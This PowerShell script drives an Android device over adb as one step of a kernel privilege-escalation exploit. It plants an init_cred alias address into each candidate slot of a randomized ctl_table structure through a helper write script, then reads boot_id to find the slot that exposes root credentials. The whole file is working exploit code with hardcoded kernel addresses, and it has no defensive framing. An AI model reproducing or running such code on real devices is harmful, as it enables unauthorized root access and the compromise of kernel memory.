# Probe which 8-byte slot of the randomized `struct ctl_table` holds `data`:
# plant the init_cred alias there and watch boot_id.  A hit reads back
# "04000000-0000-0000-..." (init_cred.usage == 4, uid/gid == 0); clobbering
# `mode` shows up as "Permission denied".
param([string]$Offsets = "10,18,20,28,30,38")

function Wait-Device {
    for ($i = 0; $i -lt 90; $i++) {
        $d = (adb devices 2>$null) -join ' '
        if ($d -match '\tdevice') {
            $b = (adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { return $true }
        }
        Start-Sleep -Seconds 4
    }
    return $false
}

$E0 = [Convert]::ToUInt64("ffffff8003bde6f0", 16)
$V = "ffffff80037848d0"     # init_cred alias

foreach ($o in ($Offsets -split ',')) {
    if (-not (Wait-Device)) { Write-Output "slot=0x$o DEVICE_LOST"; continue }
    $T = "{0:x}" -f ($E0 + [Convert]::ToUInt64($o, 16))
    $tag = "l$o"
    $out = (adb shell "sh /data/local/tmp/kread_slot.sh $tag $V $T" 2>&1) -join "`n"
    $b0 = ''; $b1 = ''
    if ($out -match 'boot_id before=(\S+)') { $b0 = $Matches[1] }
    if ($out -match 'boot_id after =(\S+)') { $b1 = $Matches[1] }
    if ($out -match 'Permission denied') {
        Write-Output "slot=0x$o MODE_CLOBBERED (EACCES)"
    } elseif ($b0 -ne '' -and $b1 -ne '' -and $b0 -ne $b1) {
        Write-Output "slot=0x$o CONTENT_CHANGED $b0 -> $b1"
    } else {
        Write-Output "slot=0x$o NOCHANGE"
    }
}
